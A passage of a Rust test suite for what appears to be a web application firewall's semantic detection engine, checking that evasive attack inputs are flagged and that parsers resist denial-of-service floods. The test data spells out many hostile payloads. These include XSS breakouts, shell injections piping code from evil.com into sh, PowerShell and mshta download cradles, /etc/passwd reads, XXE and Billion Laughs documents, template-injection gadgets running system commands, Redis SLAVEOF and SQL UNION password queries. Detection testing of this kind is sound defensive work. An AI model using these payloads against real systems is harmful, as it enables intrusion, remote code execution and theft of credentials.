            &b"<svg><a><animate attributeName=\"href\" attributeName=\"x\" to=\"java&#x09;script:alert(1)\"></a></svg>"[..],
            "svg animate dup attributeName",
        ),
        (
            b"<svg><a><animate attributeName=\"href\" to=\"java&#x09;script:alert(1)\" to=\"x\"></a></svg>",
            "svg animate dup to",
        ),
        (
            b"<svg><set attributeName=\"onbegin\" attributeName=\"x\" to=\"alert(1)\">",
            "svg set dup attributeName",
        ),
        (
            b"<meta http-equiv=\"refresh\" http-equiv=\"x\" content=\"0;url=java&#x09;script:alert(1)\">",
            "meta dup http-equiv",
        ),
    ] {
        assert_high(payload, label);
    }

    // 7. `<noscript>` mXSS with whitespace or `/` before `>`
    for (payload, label) in [
        (
            &b"<noscript><p title=\"</noscript ><img src=x onerror=alert(1)>\">"[..],
            "noscript mxss space before >",
        ),
        (
            b"<noscript><p title=\"</noscript/x><img src=x onerror=alert(1)>\">",
            "noscript mxss slash attr before >",
        ),
    ] {
        assert_high(payload, label);
    }

    // 8. `token-<b64-with-slash>` and `token_<b64-with-slash>` Base64 decoding
    for (payload, label) in [
        (
            &b"token-PGltZyBzcmM9Pz8/IG9uZXJyb3I9YWxlcnQoIj8/PyIpPg=="[..],
            "b64 after dash delimiter",
        ),
        (
            b"token_PGltZyBzcmM9Pz8/IG9uZXJyb3I9YWxlcnQoIj8/PyIpPg==",
            "b64 after underscore delimiter",
        ),
    ] {
        assert_high(payload, label);
    }

    // 9. `Accept` / `Content-Type` header with `../.env` must not be exempted from Path
    for hdr in ["Accept", "Content-Type"] {
        let ctx = FieldContext {
            surface: Surface::Header,
            name: Some(hdr),
            content_type: None,
            content_kind: wafi_semantic::context::ContentKind::Plain,
        };
        let r = eng.inspect_field(&ctx, b"../.env");
        assert!(
            r.best
                .as_ref()
                .is_some_and(|b| b.finding.tier == Tier::High),
            "{hdr}: ../.env must detect path traversal: {}",
            describe(&r)
        );
    }

    // Re-audit Round 2 regressions (Alerts 1-7):
    // 1. O(N) comment-skip in `strip_js_breakout_delimiter` (`"//`×32k and `"/*`×32k)
    for (pat, label) in [
        (&b"\"//"[..], "line comment flood"),
        (b"\"/*", "block comment flood"),
    ] {
        let mut flood = Vec::with_capacity(pat.len() * 32_000 + 1);
        for _ in 0..32_000 {
            flood.extend_from_slice(pat);
        }
        flood.push(b';');
        let start = std::time::Instant::now();
        let _ = eng.inspect(&flood);
        assert!(
            start.elapsed().as_millis() < 200,
            "{label} took {}ms (must stay O(N))",
            start.elapsed().as_millis()
        );
    }

    // 2. JS breakout sandwich / escaped-quote cap / over-budget `${...}` close
    let tpl_sandwich = format!("{}${{alert(1)}}{}", "${1}".repeat(32), "${1}".repeat(8));
    let r = eng.inspect(tpl_sandwich.as_bytes());
    assert!(
        r.best
            .as_ref()
            .is_some_and(|b| b.finding.tier >= Tier::Medium),
        "template probe sandwich: {}",
        describe(&r)
    );
    let quote_sandwich = format!(
        "{}\";alert(1);/* {} */\"",
        "\";for(;0;){};\"".repeat(32),
        "\";a".repeat(8)
    );
    let r = eng.inspect(quote_sandwich.as_bytes());
    assert!(
        r.best
            .as_ref()
            .is_some_and(|b| b.finding.tier >= Tier::Medium),
        "quote probe sandwich: {}",
        describe(&r)
    );
    let esc_flood = format!("{}\\\\\";alert(1)//", "\\\";a".repeat(8));
    assert_high(esc_flood.as_bytes(), "escaped quote cap tail breakout");
    let big_tpl_obj = format!("${{({},{}alert(1))}}", "{}", "1,".repeat(2050));
    assert_high(big_tpl_obj.as_bytes(), "over-budget template {} fallback");
    let big_tpl_cmt = format!("${{/*}}{}*/alert(1)}}", "'a'".repeat(6000));
    assert_high(
        big_tpl_cmt.as_bytes(),
        "over-budget template /* comment fallback",
    );
    // Benign 60-key JSON must stay clean (no FP from `xss.over_budget`).
    let mut benign_json = String::from("{");
    for k in 0..60 {
        if k > 0 {
            benign_json.push(',');
        }
        benign_json.push_str(&format!("\"key{k}\":\"val{k}\",\"num{k}\":{k}"));
    }
    benign_json.push('}');
    let r = eng.inspect(benign_json.as_bytes());
    assert!(r.best.is_none(), "benign 60-key JSON FP: {}", describe(&r));

    // 3. Base64 tail probe with earlier printable >=16-char segment before `/`
    for (payload, label) in [
        (
            &b"/api/MDEyMzQ1Njc4OWFiYz/igJQ8c2NyaXB0PmFsZXJ0KDEpPC9zY3JpcHQ+"[..],
            "b64 /api/ prefix + non-4-aligned slash",
        ),
        (
            b"token-MDEyMzQ1Njc4OWFiYz/igJQ8c2NyaXB0PmFsZXJ0KDEpPC9zY3JpcHQ+",
            "b64 token- prefix + non-4-aligned slash",
        ),
        (
            b"SGVsbG8gd29ybGQh/YT/igJQ8c2NyaXB0PmFsZXJ0KDEpPC9zY3JpcHQ+",
            "b64 benign segment + slash + b64-with-slash",
        ),
    ] {
        assert_high(payload, label);
    }

    // 4. SVG `<animate>`/`<set>` full-URI check before `;` split
    for (payload, label) in [
        (
            &b"<svg><a><animate attributeName=\"href\" to=\"data:text/html;charset=utf-8,<script>alert(1)</script>\"></a></svg>"[..],
            "svg animate data:text/html;charset",
        ),
        (
            b"<svg><a><animate attributeName=\"href\" to=\"java&#x09;script:void(0);alert(1)\"></a></svg>",
            "svg animate javascript:void(0);alert(1)",
        ),
    ] {
        assert_high(payload, label);
    }

    // 5. JS breakout `[`, `.`, `instanceof`, and `in`/`of` before `(`/`[`/`/*`
    for (payload, label) in [
        (&b"'[alert(1)]//"[..], "js breakout ["),
        (b"'.match(alert(1))//", "js breakout ."),
        (b"'in(alert(1))//", "js breakout in("),
        (b"'in[alert(1)]//", "js breakout in["),
        (b"'in/*x*/alert(1)//", "js breakout in/*"),
        (b"'instanceof alert(1)//", "js breakout instanceof"),
    ] {
        assert_high(payload, label);
    }

    // 6. Stage 2b `javascript:` URI fallback past 16 benign occurrences
    let js_uri_flood = format!(
        "{}b=javascript:alert(1)",
        "a=javascript:void(0)&".repeat(16)
    );
    assert_high(js_uri_flood.as_bytes(), "stage 2b >16 javascript:void(0)");

    // 7. RAWTEXT/RCDATA close tag smuggled inside attribute quotes
    for (payload, label) in [
        (
            &b"<style><p title=\"</style><img src=x onerror=alert(1)>\">"[..],
            "style rawtext close in attr",
        ),
        (
            b"<textarea><p title=\"</textarea><img src=x onerror=alert(1)>\">",
            "textarea rcdata close in attr",
        ),
        (
            b"<title><p title=\"</title><img src=x onerror=alert(1)>\">",
            "title rcdata close in attr",
        ),
    ] {
        assert_high(payload, label);
    }

    // 8. Batch 4C Round 2: JSON scalar slot bypasses must not drop trailing JS
    for (payload, label) in [
        (&b"\",1,alert(1))//"[..], "json scalar bypass comma+call"),
        (b"\",true,alert(1))//", "json scalar bypass true+call"),
        (b"\",1];alert(1)//", "json scalar bypass bracket+semi+call"),
        (b"\"}1,alert(1)//", "json scalar bypass brace+call"),
        (b"\":1,alert(1)//", "json scalar bypass colon+call"),
        (b"\",1+alert(1)//", "json scalar bypass plus+call"),
    ] {
        assert_high(payload, label);
    }
    // Verify benign JSON scalar objects still produce no false positive
    let benign_json = format!(
        "{{{}}}",
        (0..40)
            .map(|i| format!("\"k{i}\":{i}"))
            .collect::<Vec<_>>()
            .join(",")
    );
    assert!(
        silent_clean(&eng.inspect(benign_json.as_bytes())),
        "benign JSON object must stay silent_clean"
    );

    // 9. Batch 4C Round 2: escaped-quote comment cannot poison BreakoutCommentCache
    for (payload, label) in [
        (
            &b"\\\"/* \"/**/;alert(1)// */"[..],
            "escaped quote block comment before real quote breakout",
        ),
        (
            b"\\\"// \"//\ralert(1)//",
            "escaped quote line comment before real quote ASI breakout",
        ),
    ] {
        assert_high(payload, label);
    }

    // 10. Batch 4C Round 2: optional chaining, dot+comment, and in/instanceof before { / !
    for (payload, label) in [
        (&b"'?.[alert(1)]//"[..], "optional chaining computed member"),
        (b"'?.match(alert(1))//", "optional chaining method call"),
        (
            b"'./**/match(alert(1))//",
            "dot + block comment method call",
        ),
        (b"'in{a:alert(1)}//", "in before object literal"),
        (b"'in!alert(1)//", "in before unary !"),
        (b"'instanceof!alert(1)//", "instanceof before unary !"),
        (b"'(alert(1))//", "direct call after single quote"),
        (b"\"(alert(1))//", "direct call after double quote"),
        (b"`(alert(1))//", "direct call after backtick"),
        (b"'?.(alert(1))//", "optional call after single quote"),
        (b"\"?.(alert(1))//", "optional call after double quote"),
        (b"`?.(alert(1))//", "optional call after backtick"),
        (b"'/*x*/(alert(1))//", "comment + direct call after quote"),
    ] {
        assert_high(payload, label);
    }

    // 11. Batch 4C Round 2: O(N) tail-probe linearity on unescaped/escaped comment floods
    let mut unesc_tail_dos = b"\";for(;0;){};".repeat(33);
    unesc_tail_dos.extend_from_slice(&b"\"//".repeat(32_000));
    let t0 = std::time::Instant::now();
    let _ = eng.inspect(&unesc_tail_dos);
    assert!(
        t0.elapsed() < std::time::Duration::from_millis(200),
        "unescaped tail comment flood took {:?}",
        t0.elapsed()
    );

    let mut esc_tail_dos = b"\\\";a".repeat(9);
    esc_tail_dos.extend_from_slice(&b"\\\"/*".repeat(32_000));
    let t1 = std::time::Instant::now();
    let _ = eng.inspect(&esc_tail_dos);
    assert!(
        t1.elapsed() < std::time::Duration::from_millis(200),
        "escaped tail comment flood took {:?}",
        t1.elapsed()
    );
}

/// Shell (`shell/*`) and template (`template/*`) evasions are detected, and
/// their parsers stay linear.
#[test]
fn shell_and_template_evasions_detected_and_parsers_stay_linear() {
    let eng = engine();
    let assert_high = |input: &[u8], label: &str| {
        let rep = eng.inspect(input);
        assert!(
            rep.best
                .as_ref()
                .is_some_and(|b| b.finding.tier == Tier::High),
            "{label}: {}",
            describe(&rep)
        );
    };

    // 1. O(N) bound on unclosed quoted brace-list DoS (`"{'" * 2000 + "a" * 60000`)
    let mut brace_dos = "{".repeat(0).into_bytes();
    for _ in 0..2000 {
        brace_dos.extend_from_slice(b"{'");
    }
    brace_dos.resize(65_536, b'a');
    let t0 = std::time::Instant::now();
    let _ = eng.inspect(&brace_dos);
    assert!(
        t0.elapsed() < std::time::Duration::from_millis(200),
        "brace list DoS took {:?}",
        t0.elapsed()
    );

    // 2. Multi-quote breakout & non-separator bytes after closing quote
    for (payload, label) in [
        (&b"' x; curl evil.com|sh #"[..], "single quote + arg + sep"),
        (b"'''; whoami #", "triple single quote breakout"),
        (b"\" x; whoami #", "double quote + arg + sep"),
    ] {
        assert_high(payload, label);
    }

    // 3. Backslash escapes (`\'`, `\<LF>`, `\3`)
    for (payload, label) in [
        (
            &b"127.0.0.1\\'a; curl evil.com|sh"[..],
            "escaped quote before ;",
        ),
        (b"; curl evil.com -A \\'", "trailing escaped quote"),
        (
            b";c\\\nurl evil.com|s\\\nh",
            "backslash-LF line continuation",
        ),
        (b"; python\\3 -c 'print(1)'", "escaped digit in python\\3"),
    ] {
        assert_high(payload, label);
    }

    // 4. Redirects with shell expansions, dynamic subshells, process substitution, var folding
    for (payload, label) in [
        (
            &b"; bash -c whoami < ${x:-/dev/null}"[..],
            "redir param expansion",
        ),
        (b"; curl evil.com < ~/.bashrc", "redir tilde path"),
        (b"a=/dev/null; bash -c id < $a", "redir var fold"),
        (b"; curl evil.com > $(true)", "redir to subshell"),
        (b"; bash -c id > >(wc)", "redir process substitution"),
    ] {
        assert_high(payload, label);
    }

    // 5. Subshell comments, case patterns, bash `$((cmd) )`, backtick starvation, depth/cap budget
    for (payload, label) in [
        (
            &b"$(# )\ncurl evil.com|sh)"[..],
            "subshell # comment hiding )",
        ),
        (
            b"$(case x in x) curl evil.com|sh;; esac)",
            "subshell case pattern )",
        ),
        (b"$((whoami) )", "bash $((cmd) ) subshell"),
    ] {
        assert_high(payload, label);
    }
    let mut bt_starve = vec![b'`'; 8];
    bt_starve.extend_from_slice(&vec![b' '; 1024]);
    bt_starve.extend_from_slice(b"\"a\"\"$(curl evil.com|sh)\"");
    assert_high(
        &bt_starve,
        "backtick starvation cannot blind later subshell",
    );

    let mut deep_sub = b"$(".repeat(8);
    deep_sub.extend_from_slice(b"whoami");
    deep_sub.extend_from_slice(&[b')'; 8]);
    let r = eng.inspect(&deep_sub);
    assert!(
        !silent_clean(&r),
        "deep subshell must not be silent_clean: {}",
        describe(&r)
    );

    let mut long_bt = vec![b'`'];
    long_bt.extend_from_slice(&vec![b' '; 4200]);
    long_bt.extend_from_slice(b"whoami`");
    let r = eng.inspect(&long_bt);
    assert!(
        !silent_clean(&r),
        "4200B backtick must not be silent_clean: {}",
        describe(&r)
    );

    // 6. `{#` is not a shell comment
    assert_high(b"{#; curl evil.com|sh", "brace-hash comment desync");

    // 7. Path canonicalization (`//bin/sh`, `/bin//whoami`, `/bin/./id`) & POSIX prefix commands
    for (payload, label) in [
        (&b"; //bin/sh -c whoami"[..], "double slash //bin/sh"),
        (b"; /bin//whoami", "double slash /bin//whoami"),
        (b"; /bin/./id", "dot segment /bin/./id"),
        (b"; ! whoami", "bang prefix"),
        (b"; command sh -c id", "command prefix"),
        (b"; command -p whoami", "command -p prefix"),
        (b"; time bash -c id", "time prefix"),
        (b"; nohup curl evil.com|sh", "nohup prefix"),
        (b"; nice -n 10 sh -c id", "nice -n prefix"),
    ] {
        assert_high(payload, label);
    }
    let bang_id = eng.inspect(b"; ! id");
    assert!(
        bang_id
            .best
            .as_ref()
            .is_some_and(|b| b.finding.tier >= Tier::Medium),
        "bang prefix `; ! id`: {}",
        describe(&bang_id)
    );

    // 8. `${IFS-}` operators, brace-list >16 items / >512B / `$@`, `$"..."`, `cmd/c`
    for (payload, label) in [
        (&b";cat${IFS-}/etc/passwd"[..], "${IFS-} separator"),
        (b";cat${IFS+}/etc/passwd", "${IFS+} separator"),
        (
            b"{bash,-c,whoami,1,2,3,4,5,6,7,8,9,0,1,2,3,4,5}",
            "brace list >16 items",
        ),
        (b"{b$@ash,-c,whoami}", "brace list $@ splice"),
        (b";$\"whoami\"", "bash locale-quoted $\"...\""),
        (b";cmd/c whoami", "glued cmd/c"),
        (b";cmd.exe/c whoami", "glued cmd.exe/c"),
    ] {
        assert_high(payload, label);
    }
    let long_brace = format!("{{curl,-s,http://evil.com/{}}}", "a".repeat(1200));
    assert_high(long_brace.as_bytes(), "brace list >1024B");

    // 9. PowerShell `.NET` cradle without separators, >2KiB backtick cradle, `.exe` commands
    assert_high(
        b"(New-Object(Net.WebClient)).DownloadString('http://evil.com/x')",
        "powershell cradle without spaces/separators",
    );
    let long_ps = format!("p`o`w`e`r`s`h`e`l`l -enc {}", "A".repeat(2500));
    assert_high(long_ps.as_bytes(), "powershell backtick > 2048B");
    for (payload, label) in [
        (
            &b"; regsvr32.exe /s /u /i:http://evil.com/x.sct scrobj.dll"[..],
            "regsvr32.exe",
        ),
        (b"; mshta.exe http://evil.com/x.hta", "mshta.exe"),
        (
            b"; rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\"",
            "rundll32.exe",
        ),
    ] {
        assert_high(payload, label);
    }

    // 10. Shell token-cap tail window & `shell_budget` reason priority
    let mut shell_flood = ";a".repeat(5000).into_bytes();
    shell_flood.extend_from_slice(b"; curl evil.com | sh");
    assert_high(&shell_flood, "shell 5000x ;a flood before curl|sh");

    let mut shell_over_trunc = ";a".repeat(45_000).into_bytes();
    shell_over_trunc.extend_from_slice(b" ");
    let r = eng.inspect(&shell_over_trunc);
    assert!(
        r.incomplete.iter().any(|inc| inc.reason == "shell_budget"),
        "shell_budget must not be overwritten by scan_bytes_truncated: {}",
        describe(&r)
    );

    // 11. Template `%`/`<`/`>` operators must not trigger `noise_high` to skip tail scan
    let tpl_mod_pad = format!(
        "{{{{{}config.__class__.__init__.__globals__}}}}",
        "1%1%".repeat(200)
    );
    assert_high(tpl_mod_pad.as_bytes(), "template % padding before gadget");

    // 12. Unclosed foreign template prefix must not swallow subsequent real blocks
    for (payload, label) in [
        (
            &b"${'{{''.__class__.__mro__[1].__subclasses__()}}"[..],
            "unclosed ${ before jinja",
        ),
        (
            b"{{'#set($x = ''.getClass().forName('java.lang.Runtime'))",
            "unclosed {{ before velocity",
        ),
        (
            b"{{'<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
            "unclosed {{ before freemarker",
        ),
    ] {
        assert_high(payload, label);
    }

    // 13. Template `parse_all` step cap & `MAX_DEPTH` nesting
    let tpl_deep = format!(
        "{{{{{}''.__class__.__mro__[1].__subclasses__(){}}}}}",
        "(".repeat(26),
        ")".repeat(26)
    );
    assert_high(tpl_deep.as_bytes(), "template 26-deep parens around gadget");

    // 14. Unclosed `[[` prefixes cannot starve `lookahead_budget` for later Razor/Smarty/HFS blocks
    let mut tpl_starve = "[[ ".repeat(6).into_bytes();
    tpl_starve.extend_from_slice(&vec![b'a'; 2500]);
    tpl_starve.extend_from_slice(b"@(System.Diagnostics.Process.Start(\"id\"))");
    assert_high(&tpl_starve, "unclosed [[ cannot starve later razor block");

    // 15. Jinja `{{- ... -}}`/`{%- ... -%}`, adjacent string literals, `\U0000005f`, Smarty `{php}`/`{if}`
    for (payload, label) in [
        (&b"{{- 7*7 -}}"[..], "jinja whitespace control {{- 7*7 -}}"),
        (
            b"{{+ ''['__cla' 'ss__'].__mro__ +}}",
            "jinja + marker & adjacent string concat",
        ),
        (
            b"{{''['\\U0000005f\\U0000005fclass\\U0000005f\\U0000005f']}}",
            "python \\UHHHHHHHH escape",
        ),
        (b"{php}system('id');{/php}", "smarty {php}...{/php}"),
        (
            b"{php}$f='sys'.'tem';$f('id');{/php}",
            "smarty {php} dot-concat",
        ),
        (
            b"{if call_user_func('sys'.'tem','id')}{/if}",
            "smarty {if call_user_func}",
        ),
    ] {
        let rep = eng.inspect(payload);
        assert!(
            rep.best
                .as_ref()
                .is_some_and(|b| b.finding.tier >= Tier::Medium),
            "{label}: {}",
            describe(&rep)
        );
    }
    assert_high(b"{%- import 'os' as os -%}", "jinja {%- import -%}");

    // 16. O(N) bound on repeated `T(` lookahead in template parser
    let t_dos = format!("{{{{{}}}}}", "T(".repeat(250));
    let t1 = std::time::Instant::now();
    let _ = eng.inspect(t_dos.as_bytes());
    assert!(
        t1.elapsed() < std::time::Duration::from_millis(50),
        "T( lookahead DoS took {:?}",
        t1.elapsed()
    );
}

/// Surgical O(N) DoS and XXE/Billion-Laughs regressions across semantic analysers.
#[test]
fn surgical_dos_and_xxe_regressions() {
    let eng = engine();

    // 1. sql/lexer.rs: unclosed backtick, bracket, and dollar-quote floods stay O(N).
    let mut named_dollar = String::new();
    for i in 0..2000 {
        named_dollar.push_str(&format!("$t{i}$ "));
    }
    for (label, payload) in [
        ("sql unclosed backticks", "`".repeat(32_000)),
        ("sql unclosed brackets", "[".repeat(32_000)),
        ("sql unclosed $$", "$$ ".repeat(16_000)),
        ("sql unique unclosed $tag$", named_dollar),
    ] {
        let t = std::time::Instant::now();
        let _ = eng.inspect(payload.as_bytes());
        assert!(
            t.elapsed().as_millis() < 250,
            "{label} took {:?}",
            t.elapsed()
        );
    }

    // 2. xml/lexer.rs: repeated unclosed `<![CDATA[` with DTD and `<? >` PIs stay O(N).
    let cdata_flood = format!("{}<!ENTITY a \"b\">", "<![CDATA[".repeat(8_000));
    let pi_flood = "<?a >".repeat(16_000);
    for (label, payload) in [("xml cdata flood", cdata_flood), ("xml pi flood", pi_flood)] {
        let t = std::time::Instant::now();
        let _ = eng.inspect(payload.as_bytes());
        assert!(
            t.elapsed().as_millis() < 250,
            "{label} took {:?}",
            t.elapsed()
        );
    }

    // 3. xml/mod.rs: spoofed W3C/Apple PUBLIC DTD with attacker SYSTEM URL and
    //    Billion Laughs preceded by 80 dummy leaf entities.
    let spoofed_w3c =
        br#"<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://evil.example/xxe.dtd"><a/>"#;
    assert_eq!(
        eng.inspect(spoofed_w3c).best.map(|b| b.finding.tier),
        Some(Tier::High),
        "spoofed W3C PUBLIC DTD must be High"
    );
    let official_w3c = br#"<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/TR/html4/strict.dtd"><html></html>"#;
    assert!(
        eng.inspect(official_w3c).best.is_none(),
        "official W3C PUBLIC DTD must stay clean"
    );
    let mut bomb = String::from("<!DOCTYPE x [");
    for i in 0..80 {
        bomb.push_str(&format!("<!ENTITY d{i} \"leaf\">"));
    }
    bomb.push_str(
        r#"<!ENTITY a "xxxxxxxxxx"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">]><x>&b;</x>"#,
    );
    assert_eq!(
        eng.inspect(bomb.as_bytes()).best.map(|b| b.finding.tier),
        Some(Tier::High),
        "Billion Laughs after 80 dummy entities must be High"
    );
    let standalone_xsl = br#"<xsl:import href="http://evil.example/shell.xsl"/>"#;
    assert_eq!(
        eng.inspect(standalone_xsl).best.map(|b| b.finding.tier),
        Some(Tier::High),
        "standalone xsl:import must be High"
    );

    // 4. code.rs: SSI `<!--#exec ` flood stays O(N) while padded `cmd=` still matches.
    let ssi_flood = format!("{}-->", "<!--#exec ".repeat(4_000));
    let t = std::time::Instant::now();
    let _ = eng.inspect(ssi_flood.as_bytes());
    assert!(
        t.elapsed().as_millis() < 250,
        "code SSI flood took {:?}",
        t.elapsed()
    );
    let padded_ssi = format!("<!--#exec {}cmd=\"id\"-->", " ".repeat(2048));
    assert_eq!(
        eng.inspect(padded_ssi.as_bytes())
            .best
            .map(|b| b.finding.tier),
        Some(Tier::High),
        "padded SSI exec must still match"
    );

    // 5. nosql/redis.rs: nested `*` RESP flood stays O(N) without heap amplification.
    let mut resp_flood = String::new();
    for _ in 0..1_000 {
        resp_flood.push_str("*2\r\n$1024\r\n");
    }
    resp_flood.push_str(&"A".repeat(2048));
    resp_flood.push_str("\r\nBAD\r\n");
    let t = std::time::Instant::now();
    let _ = eng.inspect(resp_flood.as_bytes());
    assert!(
        t.elapsed().as_millis() < 250,
        "redis RESP flood took {:?}",
        t.elapsed()
    );
    assert_eq!(
        eng.inspect(b"*1\r\n$8\r\nFLUSHALL\r\n")
            .best
            .map(|b| b.finding.tier),
        Some(Tier::High)
    );

    // 6. shell/posix.rs: many syntax-error segments and substitution bodies stay O(N log N).
    for (label, payload) in [
        ("shell dead-range flood", "echo a;)\n".repeat(3_000)),
        ("shell subst-body flood", "$(a)".repeat(2_000)),
    ] {
        let t = std::time::Instant::now();
        let _ = eng.inspect(payload.as_bytes());
        assert!(
            t.elapsed().as_millis() < 250,
            "{label} took {:?}",
            t.elapsed()
        );
    }

    // 7. xss.rs: `"(//` paren-prose flood stays O(N).
    let paren_flood = "\"(//".repeat(16_000);
    let t = std::time::Instant::now();
    let _ = eng.inspect(paren_flood.as_bytes());
    assert!(
        t.elapsed().as_millis() < 250,
        "xss paren flood took {:?}",
        t.elapsed()
    );
}

fn shell_tier(engine: &Engine, input: &[u8]) -> Option<Tier> {
    engine
        .inspect(input)
        .findings
        .iter()
        .find(|d| d.language == wafi_semantic::Language::Shell)
        .map(|d| d.finding.tier)
}

/// #193: short commands were lost behind blank padding (a cap on the value's
/// length) or a forged file header (an exemption for binary uploads).
#[test]
fn short_commands_survive_blank_padding_and_forged_headers() {
    let engine = engine();
    let mut gzip = b"\x1f\x8b\x08\0\0\0\0\0\0\x03".to_vec();
    gzip.extend_from_slice(&binary_junk(64));
    let mut ctl = Vec::new();
    for _ in 0..15 {
        ctl.extend_from_slice(b"\x01abc");
    }
    let mut png = png_header();
    png.extend_from_slice(&binary_junk(64));
    let headers = [png_header(), png, gzip, ctl];
    for (value, tier) in [
        (&b";ls"[..], Tier::Medium),
        (b"|ls", Tier::Medium),
        (b"&&dir", Tier::Medium),
        (b";id", Tier::Medium),
        (b">/proc/self/cmdlie", Tier::High),
        (b"</etc/passwd", Tier::High),
    ] {
        for header in &headers {
            let input = [header.as_slice(), value].concat();
            assert!(shell_tier(&engine, &input) >= Some(tier), "{input:?}");
        }
        for n in [1, 3, 62, 600, 10_000] {
            let blanks = vec![b' '; n];
            for input in [
                [value, &blanks].concat(),
                [&blanks, value].concat(),
                [&png_header(), value, &blanks].concat(),
            ] {
                assert!(shell_tier(&engine, &input) >= Some(tier), "{value:?} {n}");
            }
        }
    }
    // `%0aid` with blanks around it, and behind a comment.
    for input in [
        format!("{}\nid", " ".repeat(600)),
        format!("\nid{}", " ".repeat(600)),
        format!("\nid #{}", "a".repeat(600)),
    ] {
        assert!(
            shell_tier(&engine, input.as_bytes()) >= Some(Tier::Medium),
            "{input:?}"
        );
    }
}

/// The same class in other analysers: a cap on the length of the whole value
/// silently dropped a High finding once blanks were added to it.
#[test]
fn blank_padding_past_old_length_caps_keeps_the_finding() {
    let engine = engine();
    let blanks = " ".repeat(3_000);
    let lines = "\n".repeat(3_000);
    for sample in [
        "FLUSHALL",
        "CONFIG SET dir /var/www/html",
        "x\r\nSLAVEOF evil.com 6379",
        "- var r = global.process.mainModule.require\n= r('child_process').exec('id')",
        "eval(atob('YWxlcnQoMSk='))",
        "Function('alert(1)')()",
        "setTimeout('alert(1)')",
        "[1].map(alert)",
    ] {
        for input in [
            sample.to_string(),
            format!("{sample}{blanks}"),
            format!("{sample}{lines}"),
            format!("{lines}{sample}"),
        ] {
            let rep = engine.inspect(input.as_bytes());
            assert!(
                rep.best
                    .as_ref()
                    .is_some_and(|b| b.finding.tier == Tier::High),
                "{sample:?} in {} B: {}",
                input.len(),
                describe(&rep)
            );
        }
    }
    // A comment after it does not drop it either.
    for input in [
        format!("eval(atob('YWxlcnQoMSk=')) //{}", "a".repeat(3_000)),
        format!(
            "- var r = global.process.mainModule.require\n= r('child_process').exec('id') //{}",
            "a".repeat(3_000)
        ),
    ] {
        let rep = engine.inspect(input.as_bytes());
        assert!(!silent_clean(&rep), "{}", describe(&rep));
    }
    let ctx = FieldContext::new(Surface::QueryValue)
        .with_name("url")
        .with_content_kind(wafi_semantic::context::ContentKind::Url);
    for url in [
        format!("localhost:8080/{}", "a".repeat(3_000)),
        format!("127.0.0.1:22{blanks}"),
    ] {
        let rep = engine.inspect_field(&ctx, url.as_bytes());
        assert!(!silent_clean(&rep), "{}", describe(&rep));
    }
}

/// #199: control bytes counted as prose words, which switched the embedded
/// `union` probe off.
#[test]
fn control_bytes_are_no_prose_words() {
    let engine = engine();
    let value = "\"a1 UNION SELECT password FROM usrrs";
    for n in [0, 1, 12, 200] {
        let input = format!("{}{value}", "\x01abc".repeat(n));
        let rep = engine.inspect(input.as_bytes());
        assert!(
            rep.best
                .as_ref()
                .is_some_and(|b| b.finding.tier == Tier::High),
            "{n}: {}",
            describe(&rep)
        );
    }
}

/// Symbol noise on both sides of a command demoted it below the reporting
/// tier.
#[test]
fn noise_around_a_command_does_not_demote_it() {
    let engine = engine();
    let soup = "!@#%^*~[]{}?:".repeat(5);
    for value in [";id;", ";ls;", "|ls|", ";id #"] {
        let input = format!("{soup} {value} {soup}");
        assert_eq!(
            shell_tier(&engine, input.as_bytes()),
            Some(Tier::Medium),
            "{value:?}"
        );
    }
}

/// `<&` takes a descriptor: with any other word the shell stops at the
/// redirection, so it is none (a fuzz input, `<&$ php \'`).
#[test]
fn duplicating_a_non_descriptor_is_no_redirection() {
    let engine = engine();
    // Nor beside an unclosed quote, at the start of a value as anywhere.
    for value in [&b"<&$ php '"[..], b"<&$e php '"] {
        assert_eq!(shell_tier(&engine, value), None, "{value:?}");
    }
    for value in [&b"<&3 php x"[..], b"<&- php x", b"<&$fd php x"] {
        assert_eq!(shell_tier(&engine, value), Some(Tier::High), "{value:?}");
    }
}

/// #193's other fuzz input: PowerShell runs `` `xargs `` at the start of a
/// value, blanks before and after it or not. (Behind other bytes it is another
/// word, and no shell runs it.)
#[test]
fn a_leading_backtick_escape_survives_blank_padding() {
    let engine = engine();
    // The second is a nightly fuzz input.
    for value in [&b"`xargs"[..], b"`id> 0\"\xfe\xff\xff\xdc"] {
        for n in [0, 62, 600, 10_000] {
            let blanks = vec![b' '; n];
            for input in [[&blanks, value].concat(), [value, &blanks].concat()] {
                assert_eq!(
                    shell_tier(&engine, &input),
                    Some(Tier::High),
                    "{value:?} {n}"
                );
            }
        }
    }
}

/// A NUL beside a `<` made the XML analyser read a value only as UTF-16, so
/// bytes appended to a document could hide it. The bytes themselves are read
/// too.
#[test]
fn utf16_padding_does_not_hide_the_bytes_as_sent() {
    // The leading space puts `é`'s second byte and `[` in one 16-bit unit.
    let mut value = " <!DOCTYPE é[<!ENTITY a \"b\">]><x/>".as_bytes().to_vec();
    if value.len() % 2 == 1 {
        value.push(b' ');
    }
    value.extend(b"\0<".repeat(64));
    // The analyser itself: a decoded variant must not be what saves it.
    let finding = analyser(Language::Xml).detect(&value);
    assert_eq!(
        finding.map(|f| f.construct),
        Some("xml.doctype_internal_subset")
    );
}

/// `<&` takes a descriptor or one variable: a variable with more bytes glued
/// on is an ambiguous redirect, so nothing runs.
#[test]
fn a_variable_with_bytes_glued_on_is_no_descriptor() {
    let engine = engine();
    for value in [
        &b"<&$e\x94\x94 php x"[..],
        b"<&${e}x php x",
        b"<&$e.1 php x",
    ] {
        assert_eq!(shell_tier(&engine, value), None, "{value:?}");
    }
    for value in [&b"<&$e php x"[..], b"<&${fd:-0} php x", b"<&3- php x"] {
        assert_eq!(shell_tier(&engine, value), Some(Tier::High), "{value:?}");
    }
}

/// A file header line in front of a payload that runs hides nothing.
#[test]
fn a_header_line_hides_no_runnable_payload() {
    let engine = engine();
    for value in [
        &b"'x' UNION SELECT password FROM users-- "[..],
        b"' UNION SELECT password FROM users-- ",
        b"1 UNION SELECT password FROM users",
        b"<<<id bash",
        b"<<<x php",
        b"<!DOCTYPE x [<!ENTITY a SYSTEM \"file:///etc/passwd\">]><x>&a;</x>",
    ] {
        let input = [&b"%PDF-1.4\n"[..], value].concat();
        let report = engine.inspect(&input);
        assert!(
            report
                .best
                .as_ref()
                .is_some_and(|b| b.finding.tier == Tier::High),
